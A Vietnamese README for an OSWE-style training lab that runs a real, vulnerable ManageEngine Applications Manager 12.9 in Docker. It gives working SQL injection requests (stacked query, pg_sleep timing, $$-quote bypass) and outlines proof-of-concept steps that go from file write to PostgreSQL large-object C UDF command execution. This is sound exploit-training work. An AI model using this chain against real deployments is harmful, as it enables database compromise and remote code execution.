# ManageEngine Applications Manager 12.9 (build 12900) — Linux lab (Chương 4 OSWE/WEB-300)

> **Phân biệt phiên bản:** thư mục `ManageEngine/linux/` chứa bản Linux chạy
> Docker. Bản Windows đúng với bài học (Windows Server 2012 R2, installer `.exe`,
> DLL UDF → SYSTEM) nằm ở [`../windows/`](../windows/README.md).

Lab này dùng **bản cài thật** của ManageEngine Applications Manager 12.9,
build 12900, chạy trong Docker (CentOS 7). Không còn servlet Java hay database
tự viết: JAR, class, UI, `web.xml`, PostgreSQL và cơ chế vulnerable đều lấy từ
installer gốc.

> ManageEngine Applications Manager là phần mềm **proprietary**, không có source
> code mở. Repo này mở mã nguồn phần lab/PoC, còn installer ManageEngine được
> tải từ Internet Archive và không được đóng gói trong Git. Nếu điều kiện của
> bạn bắt buộc phải dùng thành phần open-source thay cho sản phẩm proprietary,
> hãy dùng một lab khác; lab này cố ý dùng target thật.

## Nguồn installer

Installer gốc:

```text
ManageEngine_ApplicationsManager_64bit.bin
ManageEngine Applications Manager 12.9 — build 12900 (Linux x86-64)
Size:    102,640,606 bytes
SHA256:  FA6069CAF8856EF187816791C99FBE4CA2ED60B761BE3D1BD2B5A90E77535086
Wayback: https://web.archive.org/web/20231108134739id_/https://archives.manageengine.com/applications_manager/12900/ManageEngine_ApplicationsManager_64bit.bin
```

Ngày 2023-11-08 Wayback còn snapshot này; header của bản ghi lưu trữ có
`Last-Modified: 9 Sep 2016`. Kho archive hiện tại của ManageEngine không còn
build 12900, còn các build mới đã vá lỗi. `timip/OSWE` chỉ là danh sách link,
không có Docker lab.

### Lấy installer

File installer được ignore bởi Git vì nó là proprietary và nặng gần 98 MiB.
Repo cung cấp script tải + kiểm tra SHA-256:

```powershell
# Windows, từ repo root
.\ManageEngine\linux\fetch_installer.ps1
```

```bash
# Linux / Kali
bash ManageEngine/linux/fetch_installer.sh
```

Wayback đôi khi trả `429` cho IP của VPN/datacenter. Nếu vậy, dùng một exit IP
khác hoặc Cloudflare WARP ở chế độ SOCKS proxy (chỉ áp dụng cho riêng request):

```powershell
$warp = 'C:\Program Files\Cloudflare\Cloudflare WARP\warp-cli.exe'
& $warp mode proxy
& $warp connect
# Proxy WARP lắng nghe tại 127.0.0.1:40000
.\ManageEngine\linux\fetch_installer.ps1 -Proxy socks5h://127.0.0.1:40000
# Khi xong:
# & $warp disconnect
```

Script sẽ từ chối file sai kích thước hoặc sai hash. Không cần tải lại nếu file
đã có trong `ManageEngine/linux/vendor/` và hash hợp lệ.

## Thành phần thật của lab

| Thành phần | Giá trị |
|---|---|
| Sản phẩm | ManageEngine Applications Manager 12.9, Build 12900 |
| Cài đặt | `/opt/ME/AppManager12` trong container `oswe-manageengine` |
| JAR thật | `/opt/ME/AppManager12/working/WEB-INF/lib/AdventNetAppManagerWebClient.jar` — 27.169.436 byte, 1.281 class |
| Servlet cần học | `com.adventnet.appmanager.servlets.comm.AMUserResourcesSyncServlet` — có trong JAR |
| `web.xml` | `/opt/ME/AppManager12/working/WEB-INF/web.xml` |
| Mapping | `/servlet/AMUserResourcesSyncServlet` |
| Java | 1.7.0_71 bundled |
| Web server | Tomcat bundled, header `Server: Apache-Coyote/1.1` |
| PostgreSQL thật | 9.2.4 bundled |
| DB | `amdb`, cổng `15432` **bên trong container** |
| DB account | `postgres` / `appmanager`, superuser |
| Web | HTTPS `8443`, HTTP `9090` |
| Login | `admin` / `admin` tại `/index.do` |
| Cookie | `JSESSIONID_APM_9090` |

Mapping servlet trong file thật (dòng 519–520 và 591–592):

```xml
<servlet-name>AMUserResourcesSyncServlet</servlet-name>
<servlet-class>com.adventnet.appmanager.servlets.comm.AMUserResourcesSyncServlet</servlet-class>
...
<servlet-name>AMUserResourcesSyncServlet</servlet-name>
<url-pattern>/servlet/AMUserResourcesSyncServlet</url-pattern>
```

### Dữ liệu và chế độ license

- Bảng `AM_USERRESOURCESTABLE` có đúng schema của sản phẩm. Entrypoint chèn
  thêm 4 dòng mẫu `(1,101), (1,102), (2,201), (2,202)` để request bình thường
  của user `1` có output giống bài học. Đây là dữ liệu lab, không phải code thay
  thế sản phẩm.
- Installer được chọn Professional Edition. Tuy nhiên license trial 30 ngày của
  bản 2016 không còn kích hoạt được trong môi trường hiện tại (lỗi trong
  `Wield.getEvaluationExpiryDate` / `addOneMonth`), nên lab khởi động bằng
  license Free/OEM có sẵn trong installer. Vì vậy dashboard có thể hiện
  **Applications Manager OEM Edition**, footer giới hạn 5 monitor / 1 named user.
  Code vulnerable và JAR không thay đổi.
- Không cần Internet để chạy lab sau khi installer đã tải xong.

### TLS certificate tương thích trình duyệt hiện đại

Certificate gốc của bản 12.9 (năm 2007) là **RSA 1024-bit, MD5withRSA,
CN=APPLICATIONSMANAGER**. Windows Schannel và trình duyệt hiện đại từ chối cert
này. Vì vậy, **chỉ phần TLS**, entrypoint thay keystore bằng cert self-signed
CN=`manageengine`, RSA 2048/SHA-256, SAN gồm `manageengine`, `localhost`,
`127.0.0.1`;

- Cert gốc được backup tại
  `/opt/ME/AppManager12/working/apache/tomcat/appmanager.keystore.original`.
- Server vẫn dùng TLS 1.2 và connector gốc; `Server` header vẫn là
  `Apache-Coyote/1.1`.
- Muốn giữ đúng TLS gốc của bản 2016, đặt `ME_KEEP_ORIGINAL_TLS=1` trước khi
  recreate container. Khi đó host curl/browser hiện đại có thể từ chối; dùng
  Python `httpx` với `verify=False` hoặc client cũ hỗ trợ cert yếu.

```powershell
$env:ME_KEEP_ORIGINAL_TLS = '1'
.\ManageEngine\linux\lab_run.ps1 clean
.\ManageEngine\linux\lab_run.ps1 run
Remove-Item Env:\ME_KEEP_ORIGINAL_TLS
```

Việc thay cert không liên quan đến JAR, servlet, SQL query hay logic SQLi.

## Chạy lab

Yêu cầu: Docker Desktop với Linux containers (Windows) hoặc Docker Engine +
Compose (Linux/Kali). Các cổng host được dùng: `8443`, `9090`.

```powershell
# Windows — từ repo root
.\ManageEngine\linux\lab_run.ps1 run
```

```bash
# Linux / Kali — từ repo root
bash ManageEngine/linux/lab_run.sh run
```

Lần chạy đầu tiên, entrypoint sẽ tự chạy installer gốc trong container
CentOS 7. Quá trình cài đặt/cấu hình có thể mất vài phút; sau đó các lần chạy
sau dùng lại `/opt/ME` volume.

```text
Web:        https://127.0.0.1:8443/       admin / admin
HTTP:       http://127.0.0.1:9090/
JAR:        /opt/ME/AppManager12/working/WEB-INF/lib/AdventNetAppManagerWebClient.jar
DB access:  .\ManageEngine\linux\lab_run.ps1 psql
Server log: .\ManageEngine\linux\lab_run.ps1 logs
```

Certificate là self-signed. Trình duyệt sẽ cảnh báo; bỏ qua cảnh báo cho
`127.0.0.1`. Có thể thêm `127.0.0.1 manageengine` vào hosts nếu muốn dùng tên
`https://manageengine:8443/`.

Các action của launcher:

```powershell
.\ManageEngine\linux\lab_run.ps1 status
.\ManageEngine\linux\lab_run.ps1 logs       # console: installer/license/server
.\ManageEngine\linux\lab_run.ps1 psql       # psql PostgreSQL 9.2.4 bên trong container
.\ManageEngine\linux\lab_run.ps1 stop       # giữ volume
.\ManageEngine\linux\lab_run.ps1 clean      # xóa volume, lần sau cài lại bản gốc
```

Dữ liệu `/opt/ME` (cài đặt + PostgreSQL) nằm trong volume
`oswe-manageengine-data`. `stop` không xóa; `clean` xóa và lần chạy kế tiếp sẽ
cài lại.

## Kiểm tra nhanh

Sau khi `run` báo web đã sẵn sàng:

```powershell
# Request bình thường: bốn dòng seed làm output trở thành 101, 102
curl.exe -k -G "https://127.0.0.1:8443/servlet/AMUserResourcesSyncServlet" `
  --data-urlencode "ForMasRange=1" `
  --data-urlencode "userId=1"
```

```text
101
102
```

```powershell
# Thêm dấu ; để kết thúc query gốc: HTTP 200, body rỗng
curl.exe -k -G "https://127.0.0.1:8443/servlet/AMUserResourcesSyncServlet" `
  --data-urlencode "ForMasRange=1" `
  --data-urlencode "userId=1;"

# Time-based stacked query
curl.exe -k -G "https://127.0.0.1:8443/servlet/AMUserResourcesSyncServlet" `
  --data-urlencode "ForMasRange=1" `
  --data-urlencode "userId=1;SELECT pg_sleep(3);--"
```

Request cuối mất khoảng 3 giây. Đăng nhập Web UI được xác nhận bằng:

```text
GET  https://127.0.0.1:8443/index.do        # lấy JSESSIONID_APM_9090
POST https://127.0.0.1:8443/j_security_check
     j_username=admin&j_password=admin&clienttype=html
```

Browser chỉ cần mở `https://127.0.0.1:8443/` và nhập `admin` / `admin`.

### Kiểm chứng HTML-encoding trên bản thật

Khi gửi `userId=1'`, log PostgreSQL thật ghi:

```text
ERROR:  operator does not exist: integer &# integer at character 70
STATEMENT:  select distinct(RESOURCEID) from AM_USERRESOURCESTABLE where USERID=1&#39
```

Đây chính là hành vi trong lesson “How Houdini Escapes”. Dấu nháy đơn đã bị
chuyển thành `&#39;`; vì vậy payload phía sau phải dùng dollar-quoted string
`$$...$$` (hoặc `CHR`/nối chuỗi).

### Bật database logging như bài học

Mặc định bản cài đặt để `log_statement = 'none'` và
`log_min_error_statement = error`. Lỗi SQL vẫn xuất hiện trong log, còn câu
lệnh thành công chỉ được ghi sau khi bật:

```bash
docker exec -it oswe-manageengine bash
cd /opt/ME/AppManager12
sed -i "s/^#log_statement = 'none'/log_statement = 'all'/" \
  working/pgsql/data/amdb/postgresql.conf
exit
```

Khởi động lại container để PostgreSQL đọc config mới:

```powershell
docker compose -f ManageEngine\linux\docker-compose.yml restart manageengine
```

File log PostgreSQL nằm tại
`/opt/ME/AppManager12/working/pgsql/data/amdb/pgsql_log/postgresql_01.log`
(tên có thể thay đổi theo ngày). Ví dụ theo dõi log:

```powershell
docker exec oswe-manageengine sh -c "tail -f /opt/ME/AppManager12/working/pgsql/data/amdb/pgsql_log/postgresql_*.log"
```

Sau khi bật, gửi lại request `pg_sleep` và quan sát đúng câu SQL được nhận.

## PoC

PoC chạy trên **host**, không copy vào webroot. Chúng dùng `httpx` và bỏ qua
kiểm tra certificate self-signed. Repo đã có virtualenv:

```powershell
.\venv\Scripts\python.exe .\ManageEngine\linux\poc\me_basic_poc.py
```

Python khác: `python -m pip install httpx`.

### 1. Basic stacked query

```powershell
.\venv\Scripts\python.exe .\ManageEngine\linux\poc\me_basic_poc.py --userId 1
.\venv\Scripts\python.exe .\ManageEngine\linux\poc\me_basic_poc.py
```

### 2. DBA check — blind time-based

```powershell
.\venv\Scripts\python.exe .\ManageEngine\linux\poc\me_isdba.py --delay 3
```

Payload dùng `current_setting($$is_superuser$$) = $$on$$` và `pg_sleep()` như
trong bài. Kết quả đúng: trễ khoảng 3 giây và in `is_superuser = on`.

### 3. HTML-encoding và dollar-quoted string

```powershell
.\venv\Scripts\python.exe .\ManageEngine\linux\poc\me_quote_bypass.py --delay 2
```

Payload nháy đơn không delay; payload `$$...$$` delay và trả về HTTP 200.

### 4. COPY TO — ghi file

```powershell
.\venv\Scripts\python.exe .\ManageEngine\linux\poc\me_copy_write.py
docker exec oswe-manageengine cat /tmp/me_copy_proof.txt
```

### 5. Large object → UDF Linux → command execution

```powershell
.\venv\Scripts\python.exe .\ManageEngine\linux\poc\me_large_object_rce.py
docker exec oswe-manageengine cat /tmp/me_rce_proof.txt
```

Script thực hiện lại đúng các bước của chương, phía Linux:

1. `lo_unlink(1337)`.
2. `lo_import('/etc/hostname', 1337)` tạo large object metadata.
3. Chia `poc/payload/pg_exec.so` (6.760 byte) thành các page 2048 byte =
   4096 ký tự hex; page 0 `UPDATE`, các page sau `INSERT` vào
   `PG_LARGEOBJECT`.
4. `lo_export(1337, '/tmp/pg_exec.so')`.
5. `CREATE OR REPLACE FUNCTION pg_exec(text) RETURNS integer ... LANGUAGE C`.
6. `SELECT pg_exec($$id | tee /tmp/me_rce_proof.txt$$)`.

Proof mong đợi:

```text
uid=1000(postgres) gid=1000(postgres) groups=1000(postgres)
```

Command chạy trong container web/DB với user OS `postgres` (UID 1000). Nếu
command chứa các ký tự HTML-special như `&`, `<`, `>`, `"`, `'`, chúng sẽ bị
servlet mã hoá giống dấu nháy; PoC từ chối các ký tự này. Dùng pipe `|` thay cho
redirection `>` hoặc tạo ký tự trong SQL bằng `CHR(...)`.

## Whitebox: JAR và source thật

Copy JAR gốc ra host rồi mở bằng JD-GUI như video:

```powershell
docker cp oswe-manageengine:/opt/ME/AppManager12/working/WEB-INF/lib/AdventNetAppManagerWebClient.jar .
docker cp oswe-manageengine:/opt/ME/AppManager12/working/WEB-INF/web.xml .
```

JAR có **1.452 entry / 1.281 class**; class `AMUserResourcesSyncServlet` hiện
diện. `web.xml` mapping đúng endpoint. Source class khi decompile là source thật
của ManageEngine, không phải servlet tái tạo.

## UDF và khác biệt Linux

`udf/pg_exec.c` là payload `.so` dùng cho bước post-exploitation. Nó được biên
dịch với header PostgreSQL **9.2.4** (đúng bản bundled) bằng toolchain GCC 4.9
và chỉ phụ thuộc `GLIBC_2.2.5`; đã load thử thành công trong PostgreSQL 9.2.4
và thực thi lệnh dưới UID 1000.

Bản gốc trong khóa học chạy trên Windows Server 2012 R2 và dùng DLL PostgreSQL
UDF (`rev_shell.dll`). Không thể load DLL Windows trong PostgreSQL Linux; lab
này dùng đúng cơ chế large-object → export → C UDF nhưng thay DLL bằng `.so`.
Đây là khác biệt nền tảng duy nhất của chuỗi RCE; target Java/DB và SQL
injection là bản thật. Bản Windows giống khóa học nằm ở
[`../windows/`](../windows/README.md).

File payload đã build sẵn:

```text
ManageEngine/linux/poc/payload/pg_exec.so     6.760 bytes
```

Nếu sửa `udf/pg_exec.c`, phải build lại với header PostgreSQL 9.2.4 (không dùng
payload biên dịch cho PostgreSQL 15). Thư mục `udf/` giữ C source để học bài
“PostgreSQL Extensions / Build Environment”.

## Độ trung thực và giới hạn

**Là bản thật:**

- Installer ManageEngine Applications Manager 12.9 build 12900 bản Linux.
- JAR, servlet class, mapping `web.xml`, UI login và PostgreSQL bundled.
- Endpoint vulnerable, SQL error bị nuốt và trả HTTP 200 body rỗng.
- HTML-encoding dấu nháy, `Server: Apache-Coyote/1.1`, cookie
  `JSESSIONID_APM_9090`.
- PostgreSQL superuser, COPY, large object và UDF C.

**Khác course target (Windows) và giới hạn lab:**

- Course dùng target Windows Server 2012 R2, installer `.exe`, PostgreSQL
  9.2.4 x86 và cuối chuỗi là DLL UDF → `cmd.exe` dưới tài khoản service
  (SYSTEM). Bản Windows đã được dựng riêng ở
  [`../windows/`](../windows/README.md). Lab Linux dùng **installer Linux chính
  hãng** nên payload cuối là `.so` và command chạy dưới user OS `postgres`
  (UID 1000).
- License Professional trial 2016 không còn kích hoạt; lab chạy Free/OEM mode có
  sẵn. Vì vậy UI có thể hiện “OEM Edition” và giới hạn 5 monitor / 1 named user.
- Bốn dòng dữ liệu `AM_USERRESOURCESTABLE` được seed để mô phỏng output bình
  thường; sản phẩm không có sẵn các monitor/resource của target trong video.
- PostgreSQL bundled chỉ listen `127.0.0.1:15432` bên trong container, đúng cấu
  hình mặc định của installer Linux. Dùng `docker exec -it ...` để chạy psql
  trên target, hoặc action `lab_run.ps1 psql`.
- Certificate gốc RSA-1024/MD5 bị thay bằng cert RSA-2048/SHA-256 để browser
  hiện đại truy cập được; backup cert gốc nằm cạnh keystore. Có thể giữ cert
  gốc bằng `ME_KEEP_ORIGINAL_TLS=1`.
- Installer proprietary không nằm trong Git; muốn dựng lại từ clone sạch cần
  chạy script fetch trước.
- Base image là CentOS 7 (đời 2016) và Java 7/PostgreSQL 9.2.4 đã EOL. Chỉ chạy
  lab trong mạng local tin cậy.

## Nguồn tham khảo

- [Notion — Chương 4: ManageEngine AMUserResourcesSyncServlet SQL Injection RCE](https://app.notion.com/p/442e29bef78c81c39f30e52e913133ae)
- [OffSec WEB-300 2022 — ManageEngine Applications Manager](https://www.offsec.com/documentation/awae-syllabus.pdf)
- [timip/OSWE — danh sách link tham khảo](https://github.com/timip/OSWE)
- [Wayback snapshot của installer 12.9 build 12900](https://web.archive.org/web/20231108134739id_/https://archives.manageengine.com/applications_manager/12900/ManageEngine_ApplicationsManager_64bit.bin)

## Ghi chú an toàn

Lab cố ý chứa SQL injection, file write và UDF command execution. Chỉ chạy trên
máy cá nhân hoặc mạng lab tin cậy; không expose 8443/9090 ra Internet. Các port
host được bind vào `127.0.0.1`.
